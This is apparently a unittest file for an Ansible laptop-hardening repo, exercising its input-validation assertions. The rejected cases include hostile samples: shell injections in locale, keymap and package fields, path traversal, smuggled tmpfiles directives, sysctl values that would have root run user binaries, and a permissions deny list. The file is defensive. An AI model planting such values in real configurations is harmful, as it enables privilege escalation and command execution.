#!/usr/bin/env python3
"""Exercise production assertions locally without running provisioning tasks."""
import base64
import json
import os
from pathlib import Path
import pwd
import shutil
import subprocess
import tempfile
import unittest

import yaml

ROOT = Path(__file__).resolve().parent.parent
ANSIBLE = ROOT / '.venv/bin/ansible-playbook'
if not ANSIBLE.exists():
    ANSIBLE = Path(shutil.which('ansible-playbook'))
TEST_TIMEOUT = max(30, int(os.environ.get('LAPTOP_SETUP_TEST_TIMEOUT', '0')))


def guard(filename, name):
    tasks = yaml.safe_load((ROOT / filename).read_text())
    def walk(items):
        for task in items:
            yield task
            for key in ['block', 'rescue', 'always', 'tasks', 'pre_tasks', 'post_tasks']:
                yield from walk(task.get(key, []))
    result = next(task for task in walk(tasks) if name in task.get('name', ''))
    assert 'ansible.builtin.assert' in result, 'Guard tests must execute assertions only'
    return result


SSH_ENV = {'SSH_CONNECTION': '192.0.2.1 50000 192.0.2.2 22'}


def generated_key():
    with tempfile.TemporaryDirectory(prefix='guard-public-key-') as directory:
        key = Path(directory) / 'key'
        subprocess.run(['ssh-keygen', '-q', '-t', 'ed25519', '-N', '', '-C', 'fixture', '-f', str(key)], check=True)
        return key.with_suffix('.pub').read_text().strip()


class InputGuardTests(unittest.TestCase):
    def test_personal2_config_path_cannot_inject_tmpfiles_directives(self):
        task = guard('roles/claude/tasks/main.yml', 'SECURITY assert active Claude instance paths cannot inject tmpfiles directives')
        for path, accepted in [('/home/fixture/.claude-per2', True),
                               ('/home/fixture/.claude-per2\n', False),
                               ('/home/fixture/.claude-per2\nz /fixture/unrelated 0000 - - -\n#', False)]:
            with self.subTest(path=path):
                self.check(task, {'_claude_instances': [path]}, accepted)

    def test_extra_claude_config_dirs_checked_before_use(self):
        """The assert runs before the set_fact that concatenates the list, so a string fails with its message."""
        tasks = yaml.safe_load((ROOT / 'roles/claude/tasks/main.yml').read_text())
        names = [task.get('name') for task in tasks]
        check = names.index('Assert extra Claude config dirs are ~/.claude-<name>')
        self.assertEqual(names[check + 1], 'Set active Claude instance directories')
        base = {'ansible_facts': {'user_dir': '/home/fixture'}, 'claude_default_config_dir': '/home/fixture/.claude',
                'claude_personal2_config_dir': '/home/fixture/.claude-per2', 'claude_personal2_instance_enabled': True,
                'claude_work_config_dir': '/home/fixture/.claude-work', 'profile': 'work'}
        for value, accepted in [(['/home/fixture/.claude-second'], True), ('/home/fixture/.claude-second', False),
                                (['/home/fixture/.claude-x y'], False), (['/home/other/.claude-second'], False)]:
            with self.subTest(value=value):
                self.check(tasks[check:check + 2], dict(base, claude_extra_config_dirs=value), accepted)

    def check(self, task, variables, accepted, env=None):
        with tempfile.TemporaryDirectory() as directory:
            import runpy
            fixture = runpy.run_path(str(ROOT / 'scripts/secret-test-fixture.py'))['secret_fixture']
            variables, secret_files = fixture(directory, variables)
            playbook = Path(directory) / 'guard.yml'
            playbook.write_text(yaml.safe_dump([{
                'name': 'Production input guard regression', 'hosts': 'localhost',
                'gather_facts': False, 'vars': variables, 'vars_files': secret_files, 'tasks': task if isinstance(task, list) else [task],
            }], allow_unicode=True))
            env_vars = dict(os.environ, ANSIBLE_VAULT_PASSWORD_FILE=str(ROOT / 'scripts/vault-pass-ci.sh'))
            env_vars.pop('SSH_CONNECTION', None)  # lockout guards differ for runs made over SSH
            env_vars.update(env or {})
            result = subprocess.run(
                [str(ANSIBLE), '-i', 'localhost,', '-c', 'local', str(playbook)],
                cwd=ROOT, env=env_vars, capture_output=True, text=True, timeout=TEST_TIMEOUT,
            )
            self.assertEqual(result.returncode, 0 if accepted else 2, result.stdout + result.stderr)
            if not accepted:
                # rc 2 alone also matches fixture errors; the failure must come from the guard itself.
                self.assertNotRegex(result.stdout + result.stderr, r'(?i)is undefined|templating error|syntax error|error while evaluating')
            return result.stdout

    def test_user_setup_identity_guard(self):
        task = guard('site.yml', 'Assert identity vars are not CHANGE_ME')
        identity = dict(dotfiles_user_name='Example User', dotfiles_github_user='example',
                        dotfiles_user_email_personal='user@example.invalid')
        self.check(task, dict(identity, _pf_is_molecule=False), True)
        for field in identity:
            for value in (None, '', 'CHANGE_ME'):
                with self.subTest(field=field, value=value):
                    variables = dict(identity, _pf_is_molecule=False)
                    if value is None:
                        del variables[field]
                    else:
                        variables[field] = value
                    self.check(task, variables, False)

    def test_managed_ssh_agent_unit(self):
        task = guard('roles/claude/tasks/main.yml', 'Assert the SSH agent unit matches')
        template = (ROOT / 'roles/dotfiles/templates/ssh-agent.service.j2').read_text()
        expected = template.replace('{{ ansible_managed }}', 'Ansible managed').replace('{{ dotfiles_ssh_agent_timeout | int }}', '28800')
        for content, accepted in [(expected, True), (expected.replace('ExecStart=/usr/bin/ssh-agent', 'ExecStart=/tmp/rogue'), False)]:
            with self.subTest(accepted=accepted):
                self.check(task, {
                    'role_path': str(ROOT / 'roles/claude'), 'dotfiles_ssh_agent_timeout': 28800,
                    '_claude_ssh_agent_units': {'results': [{'content': base64.b64encode(content.encode()).decode()}]},
                }, accepted)

    def test_foreign_and_symlinked_user_units(self):
        tasks = yaml.safe_load((ROOT / 'roles/claude/tasks/main.yml').read_text())
        block = next(t['block'] for t in tasks if t.get('name') == 'Deploy and enable task queue systemd units')
        task = next(t for t in block if t.get('name', '').startswith('Fail on unmanaged systemd user unit files'))
        for filename, regular, accepted in [('ssh-agent.service', True, True),
                                            ('claude-queue.timer', True, True),
                                            ('foreign.service', True, False),
                                            ('ssh-agent.service', False, False)]:
            with self.subTest(filename=filename, regular=regular):
                self.check(task, {'_systemd_user_units': {'files': [
                    {'path': '/fixture/' + filename, 'isreg': regular}]}}, accepted)

    def test_managed_gnome_agent_mask(self):
        task = guard('roles/claude/tasks/main.yml', 'Assert the managed GNOME SSH agent mask')
        for regular, target, accepted in [(False, '/dev/null', True),
                                          (False, '/fixture/executable.service', False),
                                          (True, '/dev/null', False)]:
            with self.subTest(regular=regular, target=target):
                self.check(task, {'_claude_gcr_agent_mask': {'stat': {
                    'islnk': not regular, 'lnk_source': target}}}, accepted)

    def test_empty_ssh_audit_watch_directory(self):
        tasks = yaml.safe_load((ROOT / 'roles/system/tasks/main.yml').read_text())
        recognize = next(t for t in tasks if t.get('name') == 'Recognize the safe empty SSH service drop-in directory')
        assertion = guard('roles/system/tasks/main.yml', 'Fail on unexpected systemd drop-in directories')
        base = {'isdir': True, 'islnk': False, 'uid': 0, 'mode': '0755'}
        cases = [(base, 0, True), (base, 1, False),
                 (dict(base, uid=1000), 0, False), (dict(base, mode='0777'), 0, False),
                 (dict(base, islnk=True), 0, False), (dict(base, isdir=False), 0, False)]
        for metadata, entries, accepted in cases:
            with self.subTest(metadata=metadata, entries=entries):
                self.check([recognize, assertion], {
                    'system_is_container': False, 'csb_detected': False,
                    'system_systemd_dropin_whitelist': [],
                    '_system_ssh_dropin_stat': {'stat': metadata},
                    '_system_ssh_dropin_entries': {'matched': entries},
                    '_systemd_dropin_find': {'files': [{'path': '/etc/systemd/system/sshd.service.d'}]},
                }, accepted)

    def test_managed_claude_logrotate_stanza(self):
        tasks = yaml.safe_load((ROOT / 'roles/system/tasks/logrotate_sudo.yml').read_text())[0]['block']
        recognize = next(t for t in tasks if t.get('name') == 'Recognize the exact managed Claude logrotate stanza')
        reject = next(t for t in tasks if t.get('name') == 'Fail if unexpected files exist in /etc/logrotate.d')
        template = (ROOT / 'roles/claude/templates/claude-queue-poller-logrotate.j2').read_text()
        content = (template.replace('{{ ansible_managed }}', 'Ansible managed')
                   .replace('{{ claude_log_dir }}', '/home/fixture/old-logs')
                   .replace("{{ real_user_id | default(ansible_facts['user_id']) }}", 'fixture')
                   .replace('{{ _primary_group_name.stdout | trim }}', 'fixture-group'))
        cases = [(content, 0, '0644', True, True),
                 (content.replace('    copytruncate', '    postrotate\n        /fixture/rogue\n    endscript'), 0, '0644', True, False),
                 (content.replace('su fixture fixture-group', 'su root root'), 0, '0644', True, False),
                 (content, 1000, '0644', True, False), (content, 0, '0666', True, False),
                 (content, 0, '0644', False, False)]
        for text, uid, mode, regular, accepted in cases:
            with self.subTest(uid=uid, mode=mode, regular=regular, accepted=accepted):
                self.check([recognize, reject], {
                    'role_path': str(ROOT / 'roles/system'), 'is_dnf': True,
                    'real_user_id': 'fixture',
                    'claude_log_dir': '/home/fixture/new-logs',
                    'system_logrotated_whitelist': [],
                    '_logrotated_unowned': {'stdout_lines': ['/etc/logrotate.d/claude-queue-poller']},
                    '_system_claude_logrotate_stat': {'stat': {'isreg': regular, 'uid': uid, 'mode': mode}},
                    '_system_claude_logrotate_group': {'stdout': 'fixture-group'},
                    '_system_claude_logrotate_content': {'content': base64.b64encode(text.encode()).decode()},
                }, accepted)

    def test_existing_ssh_authorized_key_types(self):
        source = yaml.safe_load((ROOT / 'common/tasks/ssh_lockout_guard.yml').read_text())
        checks = [t for t in source if t.get('name') in (
            'Decode existing authorized_keys with OpenSSH before counting a login path',
            'Determine whether hardened sshd will accept any key',
            'SECURITY CRITICAL — Block provisioning over SSH when hardening would lock the session out')]
        self.assertEqual(len(checks), 3)
        public = generated_key()
        cases = [(public + '\n', True), ('sk-ssh-ed25519@openssh.com AAAA comment\n', False),
                 ('# comment\n  ' + public + '\n', True),
                 ('restrict,command="echo hello" ' + public + '\n', False),
                 ('ssh-rsa AAAA comment\n', False),
                 ('restrict,command="echo hello" ssh-rsa AAAA\n', False),
                 (public + '\nssh-rsa BBBB\n', True),
                 ('ssh-ed25519 AAAA fixture\n', False), ('malformed entry\n', False), ('# no key\n', False)]
        for over_ssh in (True, False):
            for content, accepted in cases:
                expected = accepted or not over_ssh
                with self.subTest(content=content, over_ssh=over_ssh):
                    self.check(checks, {
                        'common_project_root': str(ROOT),
                        '_pf_authorized_keys': {'content': base64.b64encode(content.encode()).decode()},
                    }, expected, SSH_ENV if over_ssh else None)

    def test_go_checksum_server(self):
        task = guard('roles/packages/tasks/install_go_tools.yml', '(1/2)')
        valid = ['sum.golang.org', 'sum.corp.com:443', '1sum.example.com', 'sum.1corp.example.com:65535']
        invalid = ['off', '', 'localhost', 'localhost:443', '127.0.0.1', '127.0.0.1:443',
                   'sum.corp.com:0', 'sum.corp.com:65536', 'sum.-corp.com', 'sum.corp.com/path', 'sum.golang.org\n', 123]
        for value in valid + invalid:
            with self.subTest(value=value):
                self.check(task, {'packages_gosumdb': value}, value in valid)

    def test_package_version_lookup(self):
        task = guard('roles/packages/tasks/main.yml', 'SECURITY assert binary version variables')
        defaults = yaml.safe_load((ROOT / 'roles/packages/defaults/main.yml').read_text())
        for version, accepted in [('0.24.0', True), ('../../bad', False), ('0.24.0 --help', False)]:
            with self.subTest(version=version):
                self.check(task, dict(defaults, packages_subctl_version=version), accepted)

    def test_subctl_module_versions(self):
        task = guard('roles/packages/tasks/install_go_tools.yml', 'Validate selected subctl module versions')
        for version, accepted in [('v0.24.0', True), ('v0.18.0', True), ('latest', False),
                                  ('v0.24.0\n', False), ('v0.24.0 -extld=bad', False)]:
            with self.subTest(version=version):
                self.check(task, {'_packages_subctl_go_modules': [
                    'github.com/submariner-io/subctl/cmd@' + version]}, accepted)

    def test_container_subctl_versions(self):
        task = guard('roles/distrobox/tasks/container-provision.yml', 'Validate pinned container subctl version')
        for version, accepted in [('v0.24.0', True), ('v0.18.0', True), ('latest', False),
                                  ('v0.24.0\n', False), ('v0.24.0 -extld=bad', False)]:
            with self.subTest(version=version):
                self.check(task, {'distrobox_subctl_version': version}, accepted)

    def test_home_permission_failure_guard(self):
        task = guard('roles/system/tasks/account_hardening.yml', 'Abort if home directory is more permissive')
        for expected, actual, accepted in [('0700', '0700', True), ('0700', '0500', True),
                                          ('0700', '0550', False), ('0700', '0670', False),
                                          ('0700', '0000', True), ('0700', '1700', False),
                                          ('0750', '0710', True), ('0750', '0740', True),
                                          ('0750', '0730', False)]:
            with self.subTest(expected=expected, actual=actual):
                self.check(task, {'system_home_mode': expected, '_home_stat': {'stat': {'mode': actual}},
                                  'real_user_home': '/public-test-home', '_home_mode_result': {}}, accepted)

    def test_container_signature_policy(self):
        task = guard('molecule/shared/verify-containers.yml', 'Assert policy.json default policy is reject')
        for policy, accepted in [([{'type': 'reject'}], True), ([{'type': 'insecureAcceptAnything'}], False),
                                 ([{'type': 'reject'}, {'type': 'insecureAcceptAnything'}], False)]:
            with self.subTest(policy=policy):
                encoded = base64.b64encode(json.dumps({'default': policy}).encode()).decode()
                self.check(task, {'verify_container_policy': {'content': encoded}}, accepted)

    def test_claude_work_sandbox_policy(self):
        task = guard('molecule/shared/verify-claude-work.yml', 'Validate Claude work settings.json')
        for failure in [None, 'sandbox', 'fallback', 'mcp', 'deny', 'self-lockout']:
            with self.subTest(failure=failure):
                settings = {'sandbox': {'enabled': False, 'failIfUnavailable': True, 'allowUnsandboxedCommands': False},
                            'enableAllProjectMcpServers': False,
                            'permissions': {'deny': ['Read(~/.claude-work/.credentials.json)',
                                                     'Edit(**/.git/hooks/**)', 'Edit(**/.githooks/**)']}}
                if failure == 'self-lockout':
                    settings['permissions']['deny'].append('Read(~/.claude-work/**)')
                if failure == 'sandbox':
                    settings['sandbox']['enabled'] = True  # claude_sandbox_enabled defaults to false
                if failure == 'fallback':
                    del settings['sandbox']['allowUnsandboxedCommands']
                if failure == 'mcp':
                    settings['enableAllProjectMcpServers'] = True
                if failure == 'deny':
                    settings['permissions']['deny'].pop()
                encoded = base64.b64encode(json.dumps(settings).encode()).decode()
                self.check(task, {'verify_claude_work_content': {'content': encoded},
                                  'verify_claude_work_settings': {'stat': {'exists': True}}}, failure is None)

    def test_debian_pam_stack_ordering(self):
        task = guard('molecule/debian/verify.yml', 'Assert pam_faillock preauth->pam_unix->authfail')
        preauth = 'auth required pam_faillock.so preauth'
        unix = 'auth [success=1 default=ignore] pam_unix.so nullok'
        authfail = 'auth [default=die] pam_faillock.so authfail'
        cases = [([preauth, unix, authfail], True),
                 ([preauth, 'auth required pam_unix.so', authfail], True),
                 ([preauth, authfail, unix], False), ([preauth, authfail], False),
                 ([preauth, 'auth [success=1 default=ignore pam_unix.so', authfail], False),
                 ([preauth, 'auth\nrequired pam_unix.so', authfail], False),
                 ([preauth, preauth, unix, authfail], False)]
        for lines, accepted in cases:
            with self.subTest(lines=lines):
                self.check(task, {'_pam_auth_content': '\n'.join(lines) + '\n'}, accepted)

    def test_sysctl_format(self):
        task = guard('roles/system/tasks/main.yml', 'Validate sysctl key and value format')
        cases = [({'net.ipv4.icmp_echo_ignore_broadcasts': 1}, True), ({'vm.swappiness': 0}, True),
                 ({'bad;key': 1}, False), ({'safe': '1\n'}, False), ({'safe': '1;bad'}, False),
                 # the kernel runs these as root; a leading '-' only makes systemd-sysctl ignore errors
                 ({'kernel.modprobe': '/home/user/.local/bin/x'}, False),
                 ({'-kernel.poweroff_cmd': '/home/user/.local/bin/x'}, False),
                 ({'kernel.hotplug': '/home/user/x'}, False), ({'kernel.usermodehelper.bset': '4294967295 31'}, False),
                 ({'kernel.core_pattern': '/home/user/core'}, False), ({'kernel.modprobe_extra': 1}, True),
                 # spellings systemd-sysctl or procps reduce to kernel.modprobe, and malformed keys
                 ({'kernel..modprobe': '/home/user/x'}, False), ({'.kernel.modprobe': '/home/user/x'}, False),
                 ({'kernel.modprobe.': '/home/user/x'}, False), ({'-.kernel.modprobe': '/home/user/x'}, False),
                 ({'kernel..core_pattern': '/home/user/x'}, False), ({'fs..binfmt_misc.register': 'x'}, False),
                 ({'Kernel.modprobe': '/home/user/x'}, False), ({'-vm.swappiness': 10}, True),
                 ({'net.bridge.bridge-nf-call-iptables': 1}, True)]
        for extra, accepted in cases:
            with self.subTest(extra=extra):
                self.check(task, {'system_is_container': False, 'csb_rhel': False,
                                  'system_sysctl_extra': extra, 'system_sysctl_extra_additional': {}}, accepted)

    def test_prefixed_managed_sysctls(self):
        path = 'roles/system/tasks/sysctl.yml'
        task = guard(path, 'Assert no toggle-managed')
        defaults = yaml.safe_load((ROOT / 'roles/system/defaults/main.yml').read_text())
        static = defaults['system_sysctl_hardening']
        toggles = next(t for t in yaml.safe_load((ROOT / path).read_text())[1]['block']
                       if t['name'].startswith('Resolve toggle'))['ansible.builtin.set_fact']['_sysctl_toggle_values']
        variables = {'system_sysctl_hardening': static, '_sysctl_toggle_values': dict.fromkeys(toggles, 0),
                     'system_sysctl_extra': {'-vm.swappiness': 10}, 'system_sysctl_extra_additional': {}}
        self.check(task, variables, True)
        # Exercise the real predicate separately for each key in a single play.
        task['loop'] = [{'name': key, 'dict': {'-' + key: 1}}
                        for key in sorted((static.keys() | toggles.keys() | {'kernel.modules_disabled'}) - {'vm.swappiness'})]
        task['ansible.builtin.assert']['that'] = ['not (' + task['ansible.builtin.assert']['that'][0] + ')']
        self.check(task, variables, True)

    def test_sysctl_extra_additional_is_checked_too(self):
        task = guard('roles/system/tasks/main.yml', 'Validate sysctl key and value format')
        self.check(task, {'system_is_container': False, 'csb_rhel': False, 'system_sysctl_extra': {},
                          'system_sysctl_extra_additional': {'kernel.modprobe': '/home/user/.local/bin/x'}}, False)

    def test_acli_site_is_an_atlassian_cloud_site(self):
        task = guard('roles/claude/tasks/acli.yml', 'SECURITY assert acli_site is an Atlassian Cloud site')
        for site, accepted in [('redhat.atlassian.net', True), ('my-team.atlassian.net', True),
                               ('evil.example', False), ('redhat.atlassian.net.evil.example', False),
                               ('redhat.atlassian.net\n', False), ('https://redhat.atlassian.net', False)]:
            with self.subTest(site=site):
                self.check(task, {'acli_site': site}, accepted)

    def test_macos_python_is_a_formula_name(self):
        task = guard('roles/dotfiles/tasks/main.yml', 'Assert dotfiles_macos_python is a Homebrew formula name')
        for value, accepted in [('python@3.14', True), ('python@3.14$(touch /tmp/x)', False), ('a b', False),
                                ('python@3.14"', False), ('`id`', False)]:
            with self.subTest(value=value):
                self.check(task, {'dotfiles_macos_python': value}, accepted)

    def test_ssh_key_basenames_are_plain_file_names(self):
        task = guard('common/tasks/pre_flight_checks.yml', 'Assert the SSH key basenames are plain file names')
        for name, accepted in [('id_ed25519_sk', True), ('id_rh_git', True), ('id.key-2', True),
                               ('../authorized_keys', False), ('..', False), ('.hidden', False), ('sub/key', False),
                               ('/etc/ssh/key', False)]:
            for variable in ('ssh_signing_key_basename', 'dotfiles_ssh_hardware_key_basename',
                             'dotfiles_ssh_redhat_key_basename'):
                with self.subTest(variable=variable, name=name):
                    self.check(task, {variable: name}, accepted)

    def test_secret_directories_are_normalized_paths_in_home(self):
        home = '/home/fixture'
        codex = guard('roles/codex/tasks/main.yml', 'Validate Codex installation method and paths')
        base = {'ansible_facts': {'user_dir': home}, 'codex_install_method': 'npm',
                'codex_npm_prefix': home + '/.npm-global', 'codex_legacy_install_dir': home + '/.local/share/codex-cli',
                'codex_work_config_dir': home + '/.codex', 'codex_personal_config_dir': home + '/.codex-personal',
                'codex_personal2_config_dir': home + '/.codex-personal2'}
        for value, accepted in [(home + '/.codex', True), (home + '/../other/.codex', False),
                                (home + '/x/../.codex', False), (home + '/./.codex', False), (home + '//.codex', False)]:
            with self.subTest(codex_work_config_dir=value):
                self.check(codex, dict(base, codex_work_config_dir=value), accepted)
        drive = [guard('roles/drive_sync/tasks/main.yml', 'Validate drive sync settings'),
                 guard('roles/drive_sync/tasks/main.yml', 'Validate drive sync vault tokens')]
        base = {'ansible_facts': {'user_dir': home}, 'is_linux': True, 'drive_sync_accounts': [],
                'drive_sync_host': 'fixture-host', 'drive_sync_tokens': {}}
        for value, accepted in [(home + '/.config/rclone/drive-sync.conf', True),
                                (home + '/../other/rclone.conf', False), ('/tmp/rclone.conf', False),
                                (home + '/.config/./rclone.conf', False)]:
            with self.subTest(drive_sync_config=value):
                self.check(drive, dict(base, drive_sync_config=value), accepted)

    def test_drive_sync_tokens_and_host(self):
        drive = [guard('roles/drive_sync/tasks/main.yml', 'Validate drive sync settings'),
                 guard('roles/drive_sync/tasks/main.yml', 'Validate drive sync vault tokens')]
        home = '/home/fixture'
        base = {'ansible_facts': {'user_dir': home}, 'is_linux': True, 'drive_sync_accounts': ['owner'],
                'drive_sync_host': 'lap1', 'drive_sync_tokens': {}, 'drive_sync_oauth_enabled': True, 'drive_sync_seed_tokens': True,
                'drive_sync_config': home + '/.config/rclone/drive-sync.conf'}
        cases = [({}, True), ({'drive_sync_host': ''}, False), ({'drive_sync_host': 'fedora'}, False),
                 ({'drive_sync_host': 'bad host'}, False), ({'drive_sync_accounts': [], 'drive_sync_host': ''}, True),
                 ({'drive_sync_tokens': {'owner': '{"refresh_token":"x"}'}}, True),
                 ({'drive_sync_tokens': {'owner': {'refresh_token': 'x'}}}, True),
                 ({'drive_sync_tokens': {'owner': '{"a":1}\ntoken2 = x'}}, False),
                 ({'drive_sync_tokens': {'owner': ['x']}}, False), ({'drive_sync_tokens': 'x'}, False)]
        for override, accepted in cases:
            with self.subTest(override=override):
                self.check(drive, dict(base, **override), accepted)

    def test_work_machines_refuse_personal_drive_sync(self):
        work = guard('roles/drive_sync/tasks/main.yml', 'Refuse personal Drive sync on a work machine')
        for profile, accounts, accepted in [('work', [], True), ('work', ['owner'], False),
                                            ('personal', ['owner'], True), ('personal', [], True)]:
            with self.subTest(profile=profile, accounts=accounts):
                self.check(work, {'is_linux': True, 'profile': profile, 'drive_sync_accounts': accounts}, accepted)

    def test_locale_and_keymap_are_plain_names(self):
        """/etc/profile.d/lang.sh evaluates /etc/locale.conf in every login shell, root's included."""
        task = guard('roles/system/tasks/timezone_locale.yml', 'SECURITY assert system_locale and system_keymap')
        base = {'system_is_container': False, 'system_locale': 'en_US.UTF-8', 'system_keymap': 'us'}
        cases = [({}, True), ({'system_locale': 'C.UTF-8'}, True), ({'system_locale': 'de_DE.UTF-8@euro'}, True),
                 ({'system_locale': 'en_US.UTF-8; id -un > /tmp/x'}, False), ({'system_locale': 'en_US.UTF-8$(id)'}, False),
                 ({'system_locale': 'en_US.UTF-8\n'}, False), ({'system_keymap': 'us; id'}, False)]
        for override, accepted in cases:
            with self.subTest(override=override):
                self.check(task, dict(base, **override), accepted)

    def test_injected_locale_never_runs_in_a_login_shell(self):
        tasks = yaml.safe_load((ROOT / 'roles/system/tasks/timezone_locale.yml').read_text())
        guard_tasks = [task for task in tasks if task.get('name', '').startswith('SECURITY assert system_locale')]
        write = next(task for task in tasks if task.get('name') == 'Set system locale')
        with tempfile.TemporaryDirectory() as directory:
            conf, marker = Path(directory) / 'locale.conf', Path(directory) / 'ran'
            write = dict(write, **{'ansible.builtin.lineinfile': dict(write['ansible.builtin.lineinfile'], path=str(conf))})
            source = {'name': 'A login shell sources it', 'ansible.builtin.command': {'argv': ['sh', '-c', '. "$1"', 'sh', str(conf)]}}
            self.check(guard_tasks + [write, source], {'system_is_container': False, 'system_keymap': 'us',
                                                       'system_locale': 'en_US.UTF-8; touch ' + str(marker)}, False)
            self.assertFalse(marker.exists())

    def test_tlp_profiles_are_known_names(self):
        task = guard('roles/system/tasks/power_management.yml', 'SECURITY assert the TLP profile values')
        base = {'system_tlp_platform_profile_ac': 'performance', 'system_tlp_platform_profile_bat': 'balanced',
                'system_tlp_cpu_energy_policy_ac': 'balance_performance', 'system_tlp_cpu_energy_policy_bat': 'balance_power'}
        for override, accepted in [({}, True), ({'system_tlp_platform_profile_ac': 'performance; id'}, False),
                                   ({'system_tlp_cpu_energy_policy_bat': 'power$(id)'}, False)]:
            with self.subTest(override=override):
                self.check(task, dict(base, **override), accepted)

    def test_work_machine_turns_on_no_personal2_account(self):
        """The personal2 accounts are another person's: personal machines only, whatever config.yml says."""
        task = guard('common/tasks/pre_flight_checks.yml', 'Assert a work machine turns on no personal2 account')
        on = [{'claude_personal2_instance_enabled': True}, {'claude_personal2_instance_enabled': 'yes'},
              {'antigravity_personal2_enabled': True}, {'agent_getty_pairs': ['claude/personal', 'claude/personal2']},
              {'claude_extra_config_dirs': ['/home/u/.claude-per2']}, {'claude_extra_config_dirs': ['/Users/u/.claude-per2/']},
              {'agent_getty_pairs': 'claude/personal2'}, {'claude_extra_config_dirs': '/home/u/.claude-per2'},
              {'codex_personal2_enabled': True}, {'codex_personal2_enabled': 'yes'}]
        off = [{}, {'claude_personal2_instance_enabled': False}, {'antigravity_personal2_enabled': 'no'},
               {'codex_personal2_enabled': False},
               {'agent_getty_pairs': None}, {'claude_extra_config_dirs': None},
               {'agent_getty_pairs': ['claude/personal', 'codex/work']}, {'claude_extra_config_dirs': ['/home/u/.claude-x']}]
        for config in on + off:
            for profile in (None, 'work', 'personal'):
                raw = dict(config, **({} if profile is None else {'profile': profile}))
                with self.subTest(config=raw):
                    self.check(task, {'_pf_config_raw': raw}, profile == 'personal' or config in off)

    def test_config_cannot_move_the_personal2_homes(self):
        """A work machine removes fixed paths and the smoke check looks there: config.yml cannot move them."""
        task = guard('common/tasks/pre_flight_checks.yml', 'Assert config.yml does not move the personal2 homes')
        for raw, accepted in [({}, True), ({'profile': 'personal'}, True),
                              ({'claude_personal2_config_dir': '/home/u/.claude-per2'}, False),
                              ({'codex_personal2_config_dir': '/home/u/.codex-other'}, False),
                              ({'codex_personal2_config_dir': None}, False)]:
            with self.subTest(raw=raw):
                self.check(task, {'_pf_config_raw': raw}, accepted)

    def test_config_ssh_port_is_a_plain_port_number(self):
        """A bool is an int to Python: true rendered Port 0 in sshd but True/tcp in firewalld."""
        task = guard('common/tasks/pre_flight_checks.yml', 'Assert ssh_port in config.yml is a plain decimal port')
        cases = [(None, True), (722, True), ('722', True), (2222, True), (65535, True),
                 (True, False), (False, False), (722.9, False), ('722.0', False), (' 722', False), ('+722', False),
                 ('7_22', False), ('722\n', False), ('0x2d2', False), (22, False), (0, False), (65536, False),
                 ('', False), ([722], False)]
        for value, accepted in cases:
            with self.subTest(value=value):
                self.check(task, {'_pf_config_raw': {} if value is None else {'ssh_port': value}}, accepted)

    def test_usbguard_allow_rules_are_narrow(self):
        task = guard('common/tasks/pre_flight_checks.yml', 'Assert USBGuard whitelist/extra_rules in play namespace')
        defaults = yaml.safe_load((ROOT / 'roles/system/defaults/main.yml').read_text())['system_usbguard_whitelist']
        cases = [('allow id 046d:c52b', True), ('allow id 1d6b:* via-port "1-1"', True),
                 ('allow id 3297:1969 name "Moonlander Mark I" with-interface one-of { 03:*:* }', True),
                 ('allow id 2109:0817 name "USB3.0 Hub" with-interface 09:00:00', True),
                 ('allow serial "abc123"', True), ('block id *:*', True), ('reject with-interface { 08:*:* }', True),
                 ('allow id *:*', False), ('allow id  *:c52b', False), ('allow id one-of { 046d:c52b *:* }', False),
                 ('allow id *:* hash "jEP/6WzviqdJ5VSeTUY8PatCNBKeaREvo2OqdplND/o="', True),
                 ('allow id *:* via-port "1-1"', False), ('allow name "Keyboard"', False), ('allow', False),
                 ('allow name "foo id bar"', False), ('allow name "x" serial "y via-port z"', True)]
        for rule, accepted in cases:
            with self.subTest(rule=rule):
                self.check(task, {'system_usbguard_whitelist': defaults, 'system_usbguard_extra_rules': [rule]},
                           accepted)

    def test_distrobox_container_name_is_not_an_inventory_host(self):
        """add_host with an inventory host's name would put that host (localhost) in the containers group."""
        task = guard('roles/distrobox/tasks/main.yml', 'SECURITY assert distrobox variables are injection-safe')
        image = 'quay.io/toolbx/fedora-toolbox:44@sha256:' + '0' * 64
        for name, accepted in [('fedora-dev', True), ('', True), ('localhost', False)]:
            with self.subTest(name=name):
                self.check(task, {'distrobox_container_image': image, 'distrobox_container_name': name}, accepted)
        # A second pass of the role in one run (molecule distrobox-role) finds its own container registered.
        for name, accepted in [('fedora-dev', True), ('localhost', False)]:
            with self.subTest(registered=name):
                register = {'name': 'Register the container', 'ansible.builtin.add_host': {'name': name, 'groups': 'containers'}}
                self.check([register, task], {'distrobox_container_image': image, 'distrobox_container_name': name}, accepted)

    def test_distrobox_provisioning_values(self):
        """The validators Play 2 and Play 3 both run on the values add_host hands to the container play."""
        tasks = yaml.safe_load((ROOT / 'roles/distrobox/tasks/validate-provision.yml').read_text())
        good = {'distrobox_packages': ['git', 'python3-pip'], 'distrobox_oc_version': '4.18.1',
                'distrobox_oc_sha256': 'a' * 64,
                'distrobox_oc_mirror_url': 'https://mirror.openshift.com/pub/openshift-v4/clients/ocp',
                'distrobox_host_exec_commands': ['podman', 'kind'], 'distrobox_golangci_lint_version': 'v2.12.2',
                'distrobox_oc_fetch_timeout': 30, 'distrobox_oc_fetch_retries': 3, 'distrobox_oc_fetch_delay': 10}
        cases = [({}, True), ({'distrobox_host_exec_commands': ['podman', 'bash']}, False),
                 ({'distrobox_oc_sha256': 'a' * 63}, False), ({'distrobox_oc_sha256': 'z' * 64}, False),
                 ({'distrobox_oc_mirror_url': 'http://mirror.example/x'}, False),
                 ({'distrobox_oc_mirror_url': 'https://mirror.example/../x'}, False),
                 ({'distrobox_oc_version': '4.18;id'}, False), ({'distrobox_packages': ['--privileged']}, False),
                 ({'distrobox_packages': ['git\ninit_hooks=x']}, False),
                 ({'distrobox_golangci_lint_version': '2.12.2'}, True), ({'distrobox_oc_fetch_timeout': '600'}, True),
                 ({'distrobox_golangci_lint_version': 'latest'}, False), ({'distrobox_golangci_lint_version': 'v2.1'}, False),
                 ({'distrobox_golangci_lint_version': 'v2.12.2@main'}, False),
                 ({'distrobox_oc_fetch_timeout': 0}, False), ({'distrobox_oc_fetch_timeout': 601}, False),
                 ({'distrobox_oc_fetch_timeout': '30s'}, False), ({'distrobox_oc_fetch_timeout': True}, False),
                 ({'distrobox_oc_fetch_retries': 0}, False), ({'distrobox_oc_fetch_retries': 21}, False),
                 ({'distrobox_oc_fetch_delay': -1}, False), ({'distrobox_oc_fetch_delay': 301}, False)]
        for override, accepted in cases:
            with self.subTest(override=override):
                self.check(tasks, dict(good, **override), accepted)

    def notes_tasks(self, *prefixes):
        found = []

        def walk(items):
            for task in items or []:
                if task.get('name', '').startswith(prefixes):
                    found.append(task)
